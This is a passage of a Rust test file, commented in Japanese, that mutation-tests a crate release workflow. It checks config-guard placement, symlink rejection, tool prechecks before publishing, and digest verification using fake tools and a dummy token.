                "        run: |\n          bash tools/ci/release-config-guard.sh\n          true\n",
            ),
        ] {
            let mutated = replace_in_job(&src, job, run, to);
            assert_ne!(src, mutated, "{job} {label}");
            let e = check_config_guard(&mutated, job).expect_err(label);
            assert!(
                e.contains(&format!("{job} の設定検査ステップの run が")),
                "{job} {label}: {e}"
            );
            assert_rejected_text(&mutated, &format!("{job} の設定検査ステップ: {label}"));
        }
    }
}

#[test]
fn mutation_config_guard_script_git_mode_and_symlink_are_rejected_with_reason() {
    // 理由: スクリプトがシンボリックリンク（git モード 120000、または作業ツリーのリンク）だと、承認 SHA の
    // コミットに含まれる内容とは別の場所のファイルを実行し得る。git のモードは出力文字列の変異で、
    // 作業ツリーの要素は実際のリンクを張った一時ディレクトリで確かめる。
    let ok =
        format!("100644 0123456789abcdef0123456789abcdef01234567 0\t{CONFIG_GUARD_SCRIPT_PATH}\n");
    check_config_guard_git_mode(&ok).unwrap_or_else(|e| panic!("{e}"));
    check_config_guard_git_mode(&ok.replacen("100644", "100755", 1)).unwrap();
    for (label, mutated) in [
        ("シンボリックリンク", ok.replacen("100644", "120000", 1)),
        ("サブモジュール", ok.replacen("100644", "160000", 1)),
        ("未追跡", String::new()),
        ("別パス", ok.replacen("release-config-guard", "other", 1)),
        ("複数件", format!("{ok}{ok}")),
    ] {
        let e = check_config_guard_git_mode(&mutated).expect_err(label);
        assert!(
            e.contains("見つからない") || e.contains("通常ファイルではない"),
            "{label}: {e}"
        );
    }
    #[cfg(unix)]
    {
        // 一時ディレクトリは `tool_dir_fixture`（一意な名前・`create_dir`・drop で削除）で作り、
        // ファイルは `write_new`（`create_new`。既存なら消さずに失敗する）で書く。
        let fixture = tool_dir_fixture(&[]);
        let base = fixture.0.clone();
        std::fs::create_dir_all(base.join("real/ci")).expect("一時ディレクトリ");
        std::fs::create_dir_all(base.join("plain/tools/ci")).expect("一時ディレクトリ");
        write_new(&base.join("real/ci/x.sh"), b"");
        write_new(&base.join("plain/tools/ci/release-config-guard.sh"), b"");
        // 通常の配置は通る。
        check_no_symlink_components(&base.join("plain"), CONFIG_GUARD_SCRIPT_PATH).unwrap();
        // ファイル・tools/ci・tools のそれぞれをリンクにすると拒否する。
        let link = |root: &str, rel: &str, target: &Path| {
            let at = base.join(root).join(rel);
            std::fs::create_dir_all(at.parent().unwrap()).unwrap();
            std::os::unix::fs::symlink(target, at).unwrap();
        };
        link(
            "f",
            "tools/ci/release-config-guard.sh",
            &base.join("real/ci/x.sh"),
        );
        link("d", "tools/ci", &base.join("real/ci"));
        link("t", "tools", &base.join("real"));
        let e = check_no_symlink_components(&base.join("f"), CONFIG_GUARD_SCRIPT_PATH)
            .expect_err("ファイルのリンク");
        assert!(
            e.contains("`release-config-guard.sh` がシンボリックリンク"),
            "{e}"
        );
        let e = check_no_symlink_components(&base.join("d"), CONFIG_GUARD_SCRIPT_PATH)
            .expect_err("tools/ci のリンク");
        assert!(e.contains("`ci` がシンボリックリンク"), "{e}");
        let e = check_no_symlink_components(&base.join("t"), CONFIG_GUARD_SCRIPT_PATH)
            .expect_err("tools のリンク");
        assert!(e.contains("`tools` がシンボリックリンク"), "{e}");
    }
}

#[test]
fn mutation_removing_package_config_guard_is_rejected_by_individual_check() {
    // 理由（イシュー #3943）: package のガードを消すと、ダイジェストを確定するジョブの rustup / cargo が
    // 未検査の設定（`rustc-wrapper`・`path` 指定のツールチェーン等）を読む。全文固定とは別に、
    // 個別検査（`check_config_guard`）が理由付きで拒否すること。
    let src = read_release_workflow();
    let (a, b) = step_range_in_job(&src, "package", CONFIG_GUARD_NAME_LINE);
    let mutated = format!("{}{}", &src[..a], &src[b..]);
    let e = check_config_guard(&mutated, "package").expect_err("package のガード削除");
    assert!(e.contains("package に設定検査ステップが無い"), "{e}");
    // build・verify・publish 側の個別検査は通る（package だけの欠落を他のジョブの検査に頼らない）。
    assert!(check_config_guard(&mutated, "build").is_ok());
    assert!(check_config_guard(&mutated, "verify").is_ok());
    assert!(check_config_guard(&mutated, "publish").is_ok());
    assert_rejected_text(&mutated, "package の設定検査ステップの削除");
}

#[test]
fn mutation_removing_verify_config_guard_is_rejected_by_individual_check() {
    // 理由（codex round 9 の P1）: verify のガードを消すと、publish が前提にする dry-run のジョブで rustup / cargo が
    // 未検査の設定（`rustc-wrapper`・`path` 指定のツールチェーン等）を読み、dry-run の結果を偽装できる。
    // 全文固定とは別に、個別検査（`check_config_guard`）と本文の同一性検査が理由付きで拒否すること。
    let src = read_release_workflow();
    let (a, b) = step_range_in_job(&src, "verify", CONFIG_GUARD_NAME_LINE);
    let mutated = format!("{}{}", &src[..a], &src[b..]);
    let e = check_config_guard(&mutated, "verify").expect_err("verify のガード削除");
    assert!(e.contains("verify に設定検査ステップが無い"), "{e}");
    // package・build・publish 側の個別検査は通る（verify だけの欠落を他のジョブの検査に頼らない）。
    for job in ["package", "build", "publish"] {
        assert!(check_config_guard(&mutated, job).is_ok(), "{job}");
    }
    assert_check_rejects(
        check_config_guard_bodies_identical,
        &mutated,
        "verify に設定検査ステップが無い",
        "verify のガード削除（同一性検査）",
    );
    assert_check_rejects(
        check_verify_steps,
        &mutated,
        "verify のステップ名の並びが許可リストと一致しない",
        "verify のガード削除（全文固定）",
    );
    assert_rejected_text(&mutated, "verify の設定検査ステップの削除");
}

#[test]
fn mutation_moving_verify_config_guard_out_of_place_is_rejected_with_reason() {
    // 理由（codex round 9 の P1）: Setup（`rustup show`）の後では rustup が未検査の設定を既に読んでいる。
    // checkout の前では検査対象（作業ツリー）がまだ無い。どちらも順序違反として拒否する。
    let src = read_release_workflow();
    let reason = "verify の設定検査は checkout の後・Setup（rustup）より前でなければならない";
    let (a, b) = step_range_in_job(&src, "verify", CONFIG_GUARD_NAME_LINE);
    let step = src[a..b].to_string();
    let without = format!("{}{}", &src[..a], &src[b..]);
    // Setup の後ろへ移す。
    let (_, setup_end) = step_range_in_job(&without, "verify", SETUP_NAME_LINE);
    let after_setup = format!("{}{}{}", &without[..setup_end], step, &without[setup_end..]);
    // checkout の前へ移す。
    let (checkout_start, _) = step_range_in_job(&without, "verify", "      - name: Checkout\n");
    let before_checkout = format!(
        "{}{}{}",
        &without[..checkout_start],
        step,
        &without[checkout_start..]
    );
    for (label, mutated) in [
        ("Setup の後ろ", after_setup),
        ("checkout の前", before_checkout),
    ] {
        assert_ne!(src, mutated, "{label}");
        let e = check_config_guard(&mutated, "verify").expect_err(label);
        assert!(e.contains(reason), "{label}: {e}");
        assert_check_rejects(
            check_verify_steps,
            &mutated,
            "verify のステップ名の並びが許可リストと一致しない",
            label,
        );
        assert_rejected_text(
            &mutated,
            &format!("verify の設定検査ステップの{label}への移動"),
        );
    }
}

#[test]
fn config_guard_bodies_are_identical_in_real_workflow() {
    // 実ファイルで、設定検査の本文（コメント除去後）が 4 ジョブとも同じで、publish の定数とも一致する。
    let src = read_release_workflow();
    check_config_guard_bodies_identical(&src).unwrap_or_else(|e| panic!("{e}"));
    for job in CONFIG_GUARD_JOBS {
        let steps = split_steps(&job_text(&src, job).unwrap()).unwrap();
        let g = step_index(&steps, "\"guard: Cargo と rustup の設定の検査\"").unwrap();
        assert_eq!(steps[g], PUBLISH_CONFIG_GUARD_STEP, "{job}");
    }
}

#[test]
fn mutation_diverging_one_config_guard_body_is_rejected_by_identity_check() {
    // 理由（codex round 9 の P1）: 1 つのジョブだけ呼び出しを変えると、そのジョブだけ検査が緩む（別スクリプトを呼ぶ等）余地
    // ができる。個別検査（`check_config_guard`）と同一性検査の両方が拒否する。
    let src = read_release_workflow();
    let from = "        run: bash tools/ci/release-config-guard.sh\n";
    assert_eq!(src.matches(from).count(), 4);
    for job in CONFIG_GUARD_JOBS {
        let mutated = replace_in_job(&src, job, from, "        run: bash tools/ci/other.sh\n");
        assert!(check_config_guard(&mutated, job).is_err(), "{job}");
        let e = check_config_guard_bodies_identical(&mutated).expect_err(job);
        assert!(
            e.contains("の設定検査ステップの本文が package と一致しない"),
            "{job}: {e}"
        );
        // package を変えた場合は、残り 3 ジョブのうち最初の build が不一致として報告される。
        let reported = if job == "package" { "build" } else { job };
        assert!(e.starts_with(reported), "{job}: {e}");
        assert_rejected_text(&mutated, &format!("{job} の設定検査ステップの本文の改変"));
    }
}

/// publish の照合ステップにある curl・jq の存在確認（codex round 9 の P1）の 4 行ずつのブロック。
const PUBLISH_CURL_PRECHECK_BLOCK: &str = "          if ! command -v curl >/dev/null 2>&1; then
            echo \"::error::environment error: curl is not available on this runner. It is required to check the published package digest, so the publish is not started.\"
            exit 1
          fi
";
const PUBLISH_JQ_PRECHECK_BLOCK: &str = "          if ! command -v jq >/dev/null 2>&1; then
            echo \"::error::environment error: jq is not available on this runner. It is required to check the published package digest, so the publish is not started.\"
            exit 1
          fi
";
const PUBLISH_AUTH_NAME_LINE: &str = "      - name: \"auth: crates.io Trusted Publishing\"\n";

#[test]
fn publish_postcheck_tools_precheck_is_present_in_real_workflow() {
    // 実ファイルで、認証・`cargo publish` より前に curl・jq の存在確認があり、公開と事後照合のステップ側の確認も残る。
    let src = read_release_workflow();
    check_publish_postcheck_tools_precheck(&src).unwrap_or_else(|e| panic!("{e}"));
    check_published_digest(&src).unwrap_or_else(|e| panic!("{e}"));
    let (a, b) = step_range_in_job(&src, "publish", PUBLISH_DIGEST_NAME_LINE);
    for block in [PUBLISH_CURL_PRECHECK_BLOCK, PUBLISH_JQ_PRECHECK_BLOCK] {
        assert_eq!(src.matches(block).count(), 1);
        assert_eq!(src[a..b].matches(block).count(), 1);
    }
}

#[test]
fn mutation_removing_publish_tool_precheck_is_rejected_with_reason() {
    // 理由（codex round 9 の P1）: 公開前の確認が無いと、curl・jq の無い runner で公開まで進み、事後照合が
    // 環境エラーで止まる（公開は取り消せず、送ったバイト列を確かめられないまま残る）。公開と事後照合のステップ側の
    // 確認は残したまま、照合ステップの確認だけを消す。
    let src = read_release_workflow();
    for (label, block) in [
        ("curl", PUBLISH_CURL_PRECHECK_BLOCK),
        ("jq", PUBLISH_JQ_PRECHECK_BLOCK),
    ] {
        let (a, b) = step_range_in_job(&src, "publish", PUBLISH_DIGEST_NAME_LINE);
        let at = a + src[a..b].find(block).expect("照合ステップの確認ブロック");
        let mutated = format!("{}{}", &src[..at], &src[at + block.len()..]);
        assert_check_rejects(
            check_publish_postcheck_tools_precheck,
            &mutated,
            "より前のステップに、事後照合が使う curl・jq と公開の上限に使う timeout の存在確認が無い",
            label,
        );
        // 公開と事後照合のステップ側の確認は無傷（個別検査は認証より後ろの写しで満たされない）。
        assert!(check_published_digest(&mutated).is_ok(), "{label}");
        assert_check_rejects(
            check_publish_steps,
            &mutated,
            "publish のステップ `\"guard: パッケージのダイジェスト照合\"` の本文が固定内容と一致しない",
            label,
        );
        assert_rejected_text(&mutated, &format!("公開前の {label} の存在確認の削除"));
    }
}

#[test]
fn mutation_weakening_publish_tool_precheck_is_rejected_with_reason() {
    // 理由（codex round 9 の P1）: `exit 1` を消す・固定文に変数を展開する形は、確認があっても止まらない
    // （または入力を ::error:: 行へ出す）。確認を cargo の起動より後へ移す形は、確認より先に cargo が動く。
    let src = read_release_workflow();
    let (a, b) = step_range_in_job(&src, "publish", PUBLISH_DIGEST_NAME_LINE);
    let in_step = |from: &str, to: &str| -> String {
        let at = a + src[a..b].find(from).expect("照合ステップの変異元");
        format!("{}{to}{}", &src[..at], &src[at + from.len()..])
    };
    let no_exit = in_step(
        PUBLISH_CURL_PRECHECK_BLOCK,
        &PUBLISH_CURL_PRECHECK_BLOCK.replacen("            exit 1\n", "", 1),
    );
    let expanded = in_step(
        PUBLISH_JQ_PRECHECK_BLOCK,
        &PUBLISH_JQ_PRECHECK_BLOCK.replacen("so the publish", "so ${RELEASE_CRATE}", 1),
    );
    for (label, mutated, tool) in [
        ("exit 1 の削除", no_exit, "curl"),
        ("変数の展開", expanded, "jq"),
    ] {
        assert_check_rejects(
            check_publish_postcheck_tools_precheck,
            &mutated,
            &format!(
                "の {tool} の存在確認が「固定文の環境エラー → `exit 1` → `fi`」で止めていない"
            ),
            label,
        );
        assert_rejected_text(&mutated, label);
    }
    // 確認の 2 ブロックを `cargo package` の行の後ろへ移す。
    let cargo_line = "          package_crate\n";
    let both = format!("{PUBLISH_CURL_PRECHECK_BLOCK}{PUBLISH_JQ_PRECHECK_BLOCK}");
    let step =
        src[a..b]
            .replacen(&both, "", 1)
            .replacen(cargo_line, &format!("{cargo_line}{both}"), 1);
    assert_ne!(step, src[a..b]);
    let moved = format!("{}{step}{}", &src[..a], &src[b..]);
    assert_check_rejects(
        check_publish_postcheck_tools_precheck,
        &moved,
        "curl・jq・timeout の存在確認が cargo の起動より後にある",
        "cargo の後ろへの移動",
    );
    assert_rejected_text(&moved, "公開前の確認の cargo の後ろへの移動");
}

#[test]
fn mutation_removing_publish_digest_exit_is_rejected_by_exit_count() {
    // 理由: 照合ステップの失敗経路（curl・jq の欠落・期待値の形式不正・.crate の件数不正・不一致）のどれか
    // 1 つから `exit 1` を消すと、その経路で止まらず公開へ進む。全文固定とは別に、`check_digest_binding` の
    // `exit 1` の下限（5 個）が拒否する（curl・jq の確認を足したことで下限が空洞化しないようにする）。
    let src = read_release_workflow();
    let (a, b) = step_range_in_job(&src, "publish", PUBLISH_DIGEST_NAME_LINE);
    let from = "              echo \"::error::the package digest from the package job is missing or malformed.\"\n              exit 1\n";
    let at = a + src[a..b]
        .find(from)
        .expect("照合ステップの形式確認ブロック");
    let to = "              echo \"::error::the package digest from the package job is missing or malformed.\"\n";
    let mutated = format!("{}{to}{}", &src[..at], &src[at + from.len()..]);
    assert_check_rejects(
        check_digest_binding,
        &mutated,
        "publish のダイジェスト照合ステップの `exit 1` が 6 個（7 個以上必要）",
        "形式確認の exit 1 の削除",
    );
    assert_rejected_text(&mutated, "照合ステップの形式確認の exit 1 の削除");
}

#[test]
fn mutation_moving_publish_tool_precheck_after_auth_or_publish_is_rejected() {
    // 理由（codex round 9 の P1）: 確認を持つステップを認証の後ろ（短期トークンの取得後）や `cargo publish` の
    // 後ろへ移すと、ツールの無い runner でも公開まで進む。照合ステップごと移す形を、確認の位置の検査が拒否する。
    let src = read_release_workflow();
    let (a, b) = step_range_in_job(&src, "publish", PUBLISH_DIGEST_NAME_LINE);
    let step = src[a..b].to_string();
    let without = format!("{}{}", &src[..a], &src[b..]);
    let (_, auth_end) = step_range_in_job(&without, "publish", PUBLISH_AUTH_NAME_LINE);
    let after_auth = format!("{}{}{}", &without[..auth_end], step, &without[auth_end..]);
    let (_, cargo_end) = step_range_in_job(&without, "publish", PUBLISH_STEP_NAME_LINE);
    let after_publish = format!("{}{}{}", &without[..cargo_end], step, &without[cargo_end..]);
    for (label, mutated) in [
        ("認証の後ろ", after_auth),
        ("cargo publish の後ろ", after_publish),
    ] {
        assert_ne!(src, mutated, "{label}");
        assert_check_rejects(
            check_publish_postcheck_tools_precheck,
            &mutated,
            "publish の認証・`cargo publish` より前のステップに、事後照合が使う curl・jq と公開の上限に使う timeout の存在確認が無い",
            label,
        );
        assert_rejected_text(&mutated, &format!("照合ステップの{label}への移動"));
    }
}

/// 実行テスト用の一時ディレクトリ（`CARGO_TARGET_TMPDIR` 配下、#637）。drop 時に削除する。
#[cfg(unix)]
struct ToolDirFixture(std::path::PathBuf);

#[cfg(unix)]
impl Drop for ToolDirFixture {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

/// `CARGO_TARGET_TMPDIR` 配下に一意な空ディレクトリを作り、`tools` の名前の実行可能な空スクリプトを置く。
#[cfg(unix)]
fn tool_dir_fixture(tools: &[&str]) -> ToolDirFixture {
    use std::os::unix::fs::PermissionsExt;
    use std::sync::atomic::{AtomicUsize, Ordering};
    static SEQ: AtomicUsize = AtomicUsize::new(0);
    let base = std::path::Path::new(env!("CARGO_TARGET_TMPDIR"));
    std::fs::create_dir_all(base).expect("一時領域を作れない");
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let root = base.join(format!(
        "release-tool-precheck-{}-{}-{nanos}",
        std::process::id(),
        SEQ.fetch_add(1, Ordering::SeqCst)
    ));
    std::fs::create_dir(&root)
        .unwrap_or_else(|e| panic!("一時ディレクトリを作れない（既存なら消さずに失敗する）: {e}"));
    let fixture = ToolDirFixture(root);
    for tool in tools {
        let path = fixture.0.join(tool);
        std::fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .open(&path)
            .unwrap_or_else(|e| panic!("{tool} を作れない: {e}"));
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755))
            .unwrap_or_else(|e| panic!("{tool} の権限を変えられない: {e}"));
    }
    fixture
}

/// 親プロセスの PATH から bash の絶対パスを探す（子プロセスの PATH は検査用に差し替えるため）。
#[cfg(unix)]
fn bash_path() -> std::path::PathBuf {
    let path = std::env::var_os("PATH").expect("PATH が無い");
    std::env::split_paths(&path)
        .map(|d| d.join("bash"))
        .find(|p| p.is_file())
        .expect("bash が見つからない（スキップせず失敗とする）")
}

/// 親プロセスの PATH に実行可能な `name` があるかどうか。
#[cfg(unix)]
fn on_parent_path(name: &str) -> bool {
    use std::os::unix::fs::PermissionsExt;
    std::env::var_os("PATH")
        .map(|path| {
            std::env::split_paths(&path).any(|d| {
                std::fs::metadata(d.join(name))
                    .map(|m| m.is_file() && m.permissions().mode() & 0o111 != 0)
                    .unwrap_or(false)
            })
        })
        .unwrap_or(false)
}

/// `shasum -a 256` を呼ぶ `sha256sum` だけを置いた一時ディレクトリ。出力の形（`<64 桁の 16 進数>  <パス>`）は
/// `sha256sum` と同じで、スクリプトとテストは先頭の欄だけを使う。`ToolDirFixture` の drop で削除される
/// （呼び出し側は子プロセスの終了まで保持する。codex round 22 の P2）。
#[cfg(unix)]
fn sha256sum_shim() -> ToolDirFixture {
    let dir = tool_dir_fixture(&[]);
    write_executable(
        &dir.0.join("sha256sum"),
        "#!/bin/sh\nexec shasum -a 256 \"$@\"\n",
    );
    dir
}

/// `sha256_test_path` が返す、子プロセスの PATH と、それが参照する shim の一時ディレクトリ（使う場合のみ）。
/// shim は drop で削除されるため、PATH を渡した子プロセスが終わるまで値を保持する。
#[cfg(unix)]
struct Sha256Path {
    path: String,
    _shim: Option<ToolDirFixture>,
}

/// `sha256sum` を使う実ファイルのスクリプト（設定ガード・ダイジェスト）を実行するテストの、子プロセスの PATH。
/// 親の PATH に `sha256sum` があればそのまま返す（ホステッドランナーでは実物を使う）。GNU coreutils を入れていない
/// macOS のように `sha256sum` が無く `shasum` がある環境では、`sha256sum_shim` を先頭に足す（codex round 20 の
/// P1。`make test` をその環境でも通す）。どちらも無ければスキップせず失敗する。スクリプト本体
/// （`tools/ci/release-*.sh`）は変えない（実行環境は ubuntu の coreutils が前提で、全文も固定している）。
/// ツールの欠落を確かめるテストは、この PATH を使わない。
#[cfg(unix)]
fn sha256_test_path() -> Sha256Path {
    let parent = std::env::var("PATH").unwrap_or_default();
    if on_parent_path("sha256sum") {
        return Sha256Path {
            path: parent,
            _shim: None,
        };
    }
    assert!(
        on_parent_path("shasum"),
        "sha256sum も shasum も見つからない（スキップせず失敗とする）"
    );
    let shim = sha256sum_shim();
    Sha256Path {
        path: format!("{}:{parent}", shim.0.display()),
        _shim: Some(shim),
    }
}

/// `sha256_test_path` の PATH で `sha256sum -- <file>` を実行し、先頭の欄（ダイジェスト）を返す。
#[cfg(unix)]
fn sha256_of(file: &Path) -> String {
    let sha = sha256_test_path();
    let out = std::process::Command::new(bash_path())
        .arg("-c")
        .arg("set -euo pipefail; sha256sum -- \"$1\" | cut -d ' ' -f 1")
        .arg("sha256")
        .arg(file)
        .env_clear()
        .env("PATH", &sha.path)
        .output()
        .expect("bash を起動できない");
    assert!(
        out.status.success(),
        "sha256sum が失敗した: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8_lossy(&out.stdout).trim_end().to_string()
}

#[cfg(unix)]
#[test]
fn sha256_test_path_and_shim_produce_known_digest() {
    // テスト用の PATH（実物または shim）と、shim 自体（`shasum` がある環境のみ）が、既知の値を返すこと。
    // `abc` の SHA-256 は FIPS 180-2 の例示値。
    const ABC: &str = "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad";
    let dir = tool_dir_fixture(&[]);
    let file = dir.0.join("abc");
    std::fs::write(&file, b"abc").expect("書き込み");
    assert_eq!(sha256_of(&file), ABC);
    if on_parent_path("shasum") {
        let shim = sha256sum_shim();
        let shim_dir = shim.0.clone();
        let out = std::process::Command::new(bash_path())
            .arg("-c")
            .arg("set -euo pipefail; sha256sum -- \"$1\" | cut -d ' ' -f 1")
            .arg("sha256")
            .arg(&file)
            .env_clear()
            .env(
                "PATH",
                format!(
                    "{}:{}",
                    shim_dir.display(),
                    std::env::var("PATH").unwrap_or_default()
                ),
            )
            .output()
            .expect("bash を起動できない");
        assert!(out.status.success());
        assert_eq!(String::from_utf8_lossy(&out.stdout), format!("{ABC}\n"));
        // drop で shim の一時ディレクトリが消える（残置しない）。
        drop(shim);
        assert!(!shim_dir.exists(), "shim の一時ディレクトリが残っている");
    }
}

#[cfg(unix)]
#[test]
fn publish_tool_precheck_stops_when_curl_or_jq_is_missing_by_execution() {
    // 照合ステップの本文のうち、期待値の形式確認より前（`set -euo pipefail` と curl・jq・timeout の確認）を、PATH を
    // 一時ディレクトリだけにした bash で実行する。1 つでも無ければ固定文で `exit 1`、全てあれば先へ進む
    // （timeout は codex round 12 の P1。上限なしで公開へ進まない）。
    let script = guard_script(PUBLISH_DIGEST_STEP).expect("run 本文");
    let cut = script
        .find("\nrequire_expected_digest\n")
        .expect("期待値の形式確認の呼び出し")
        + 1;
    let prefix = format!("{}echo PRECHECK_PASSED\n", &script[..cut]);
    let bash = bash_path();
    for (tools, want_ok, want_msg) in [
        (&[][..], false, "curl is not available"),
        (&["jq"][..], false, "curl is not available"),
        (&["curl"][..], false, "jq is not available"),
        (&["curl", "timeout"][..], false, "jq is not available"),
        (&["curl", "jq"][..], false, "timeout is not available"),
        (&["jq", "timeout"][..], false, "curl is not available"),
        (&["curl", "jq", "timeout"][..], true, "PRECHECK_PASSED"),
    ] {
        // ETXTBSY（並列テストの fork と重なる過渡的な失敗）に限り、新しい一時ディレクトリでやり直す。
        let out = retry_on_text_file_busy(&format!("{tools:?}"), || {
            let dir = tool_dir_fixture(tools);
            let out = std::process::Command::new(&bash)
                .arg("-c")
                .arg(&prefix)
                .env_clear()
                .env("PATH", &dir.0)
                .output()
                .expect("bash を起動できない");
            let text = format!(
                "{}{}",
                String::from_utf8_lossy(&out.stdout),
                String::from_utf8_lossy(&out.stderr)
            );
            (text, out)
        });
        let stdout = String::from_utf8_lossy(&out.stdout);
        assert_eq!(out.status.success(), want_ok, "{tools:?}: {stdout}");
        assert!(stdout.contains(want_msg), "{tools:?}: {stdout}");
        if !want_ok {
            assert_eq!(out.status.code(), Some(1), "{tools:?}");
            assert!(!stdout.contains("PRECHECK_PASSED"), "{tools:?}");
        }
    }
}

#[test]
fn mutation_removing_digest_log_line_is_rejected() {
    // 理由: ログ行が無いと、初回のローカル公開で所有者が `gh run view --log` からダイジェストを読めない。
    let src = read_release_workflow();
    let line = "          echo \"release-crate-sha256=${crate_sha256}\"\n";
    assert_eq!(src.matches(line).count(), 1);
    let mutated = src.replace(line, "");
    assert_rejected_text(&mutated, "ダイジェストのログ行の削除");
    assert!(check_digest_binding(&mutated).is_err());
}

// ---- codex round 10 の P1: 公開と事後照合を 1 つのステップにまとめた形の実行テスト ----
//
// 実ファイルの「publish: cargo publish と公開物のダイジェストの事後照合」の `run:` 本文を、PATH を一時ディレクトリ
// だけにした bash で実行する。`cargo`・`curl`・`jq`・`timeout`・`sleep` は偽物（bash の組み込みだけで書いた
// スクリプト）に、`mktemp`・`rm` は実物へのラッパー（絶対パスは env で渡す）に差し替える（実ネットワークには
// 出ない）。jq を偽物にしたのは codex round 13 の P1（jq の無い環境で `cargo test -p xtask` が準備の段階で
// 失敗しないようにする）。偽 jq が実物と同じ出力になることは、実物の jq を使う差分テスト
// `fake_jq_matches_real_jq_on_index_fixtures` が確かめる（CI〔`CI` 環境変数あり〕では jq を必須にし、手元で
// jq が無ければその 1 件だけ実行を見送って理由を出力する）。偽 `cargo` はトークンが env に見えることを、
// 偽 `curl` と偽 `jq` はトークンが env に見えないこと（`unset` 済み）を検査し、違反は標準エラーへの印と
// 終了コード 97 / 98 で知らせる。偽 `sleep` は引数を記録するだけで待たない（再試行の回数・間隔は本番の値のまま、
// env での上書きは設けない）。

/// 実行テストで渡すダミーのトークン（実クレデンシャルではない）。
#[cfg(unix)]
const DUMMY_TOKEN: &str = "dummy-token-for-contract-test";
/// 実行テストの期待値（package ジョブのダイジェストの代わり。不一致用の本文は `INDEX_MISMATCH`）。
#[cfg(unix)]
const DUMMY_EXPECTED_SHA: &str = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
/// 偽 `cargo` がトークンを見たときの印（トークンが渡っていない実行を空振りの合格にしない）。
#[cfg(unix)]
const CARGO_SAW_TOKEN: &str = "FAKE_CARGO_SAW_TOKEN";
/// 偽 `curl`・`jq` のラッパーがトークンを見たときの印（`unset` の欠落・位置の誤り）。
#[cfg(unix)]
const TOOL_SAW_TOKEN: &str = "FAKE_TOOL_SAW_TOKEN";

/// 実ファイルから公開と事後照合のステップの `run:` 本文を取り出す。
#[cfg(unix)]
fn publish_step_script(src: &str) -> String {
    let Jobs { publish, .. } = jobs(src).expect("ジョブの範囲");
    let steps = split_steps(&publish).expect("ステップ");
    let i = step_index(&steps, PUBLISH_STEP_NAME).expect("公開と事後照合のステップ");
    guard_script(&steps[i]).expect("run 本文")
}

/// 親プロセスの PATH から `tool` の絶対パスを探す（子プロセスの PATH は検査用に差し替えるため）。
#[cfg(unix)]
fn host_tool(tool: &str) -> std::path::PathBuf {
    let path = std::env::var_os("PATH").expect("PATH が無い");
    std::env::split_paths(&path)
        .map(|d| d.join(tool))
        .find(|p| p.is_file())
        .unwrap_or_else(|| panic!("{tool} が見つからない（スキップせず失敗とする）"))
}

/// ファイルを `create_new` で書く（既存なら消さずに失敗する。一時フィクスチャの規約は Drop ガード + `create_new`）。
#[cfg(unix)]
fn write_new(path: &std::path::Path, body: &[u8]) {
    use std::io::Write as _;
    let mut f = std::fs::OpenOptions::new()
        .write(true)
        .create_new(true)
        .open(path)
        .unwrap_or_else(|e| panic!("{} を作れない: {e}", path.display()));
    f.write_all(body)
        .unwrap_or_else(|e| panic!("{} へ書けない: {e}", path.display()));
}

/// 実行可能なスクリプトを書く（作成は `create_new`。既存なら消さずに失敗する）。
#[cfg(unix)]
fn write_executable(path: &std::path::Path, body: &str) {
    use std::io::Write as _;
    use std::os::unix::fs::PermissionsExt;
    let mut f = std::fs::OpenOptions::new()
        .write(true)
        .create_new(true)
        .open(path)
        .unwrap_or_else(|e| panic!("{} を作れない: {e}", path.display()));
    f.write_all(body.as_bytes()).expect("書き込み");
    std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o755)).expect("権限");
}

/// 実行テストの 1 ケース。`cargo_exit` は偽 `cargo` の終了コード、`index` は偽 `curl` が返す本文
/// （`None` は取得の失敗 = 初回公開の 404 相当）。
#[cfg(unix)]
struct PublishCase {
    name: &'static str,
    cargo_exit: i32,
    /// 偽 `timeout` が返す終了コード（`None` はコマンドの終了コードをそのまま返す。`Some(124)` は上限に達して
    /// 止めた場合、`Some(137)` は KILL まで進んだ場合の代わり。codex round 12 の P1）。
    timeout_exit: Option<i32>,
    index: Option<&'static str>,
    want_exit: i32,
    /// 出力に含まれるべき文字列。
    want: &'static [&'static str],
    /// 出力に含まれてはならない文字列。
    deny: &'static [&'static str],
    /// 偽 `curl` の呼び出し回数と、偽 `sleep` の呼び出し（引数）。
    curl_calls: usize,
    sleeps: usize,
}

/// 対象版（1.2.3）の行を持つ index の本文（cksum は期待値と一致）。
#[cfg(unix)]
const INDEX_MATCH: &str = "{\"name\":\"fandhe-frontend-core\",\"vers\":\"1.2.2\",\"deps\":[],\"cksum\":\"cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc\",\"features\":{},\"yanked\":false}\n{\"name\":\"fandhe-frontend-core\",\"vers\":\"1.2.3\",\"deps\":[],\"cksum\":\"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\",\"features\":{},\"yanked\":false}\n";
/// 対象版の行を持つが cksum が期待値と違う本文。
#[cfg(unix)]
const INDEX_MISMATCH: &str = "{\"name\":\"fandhe-frontend-core\",\"vers\":\"1.2.3\",\"deps\":[],\"cksum\":\"bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb\",\"features\":{},\"yanked\":false}\n";
/// 対象版の行が 2 件で、先頭は期待値と一致し、末尾の cksum が空文字列の本文（codex round 16 の P1。コマンド置換が
/// 末尾の改行を落とすと、期待値だけが残って成功してしまう形）。
#[cfg(unix)]
const INDEX_DUPLICATE_LAST_EMPTY: &str = "{\"name\":\"fandhe-frontend-core\",\"vers\":\"1.2.3\",\"deps\":[],\"cksum\":\"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\",\"features\":{},\"yanked\":false}\n{\"name\":\"fandhe-frontend-core\",\"vers\":\"1.2.3\",\"deps\":[],\"cksum\":\"\",\"features\":{},\"yanked\":false}\n";
/// 対象版の行が 2 件で、どちらも cksum が期待値と一致する本文（重複は値が同じでも受け付けない）。
#[cfg(unix)]
